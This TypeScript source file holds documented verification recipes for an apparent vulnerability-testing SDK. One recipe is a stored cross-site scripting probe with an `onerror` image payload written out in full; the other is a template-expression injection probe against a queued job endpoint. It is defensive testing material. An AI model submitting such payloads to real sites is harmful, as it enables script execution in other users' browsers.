/**
 * Worked multi-step recipes of the topic pages (`layer: verify`), as script lines `sdk-docs-pages.ts` fences verbatim.
 * `tests/psdk2-na-4clusters-dx-pins.test.ts` runs each one through the production prove host on a loopback app: it
 * confirms on the vulnerable build and rejects on the clean twin.
 */

/** One user stores the payload, another user's page renders it (`xss_stored`). */
export const CROSS_USER_STORED_BROWSER_RECIPE: readonly string[] = [
  'const { owner: writer, peer: viewer } = kovo.users',
  "if (!writer || !viewer) throw new Error('needs two users')",
  "const nonce = kovo.mint('browserExecNonce')",
  "const bio = '<img src=x onerror=\"__kovoAttestExecution(\\'' + nonce + '\\')\">'",
  'const view = async () => {',
  '  const page = await viewer.newPage() // opened inside the callback, so its requests belong to it',
  "  await page.goto('/profile')",
  '}',
  'await kovo.setup(async () => {',
  "  await writer.fetch('/profile') // both users read the clean page before the write",
  "  await viewer.fetch('/profile')",
  '})',
  "await kovo.probe(() => writer.fetch('/profile', { method: 'POST', json: { bio } }), { observe: view })",
]

/** The create request only queues a job; its result is polled by job id (`compute_expr`, stored). */
export const QUEUED_JOB_RECIPE: readonly string[] = [
  'const { owner } = kovo.users',
  "if (!owner) throw new Error('needs one user')",
  "const m = kovo.mint('mathChallenge', { openDelim: '{{', closeDelim: '}}' })",
  "let job = ''",
  'const create = async (expr: string) => {',
  "  const res = await owner.fetch('/jobs', { method: 'POST', json: { expr } })",
  '  job = ((await res.json()) as { id: string }).id',
  '  return res',
  '}',
  'const poll = async () => {',
  "  const { reads } = await kovo.settle(() => owner.fetch('/jobs/' + job), {",
  "    until: async res => ((await res.json()) as { status: string }).status === 'done',",
  '  })',
  '  return reads.at(-1)!.value',
  '}',
  'await kovo.control(() => create(m.benign))',
  'await kovo.probe(() => create(m.expr), { observe: poll })',
]
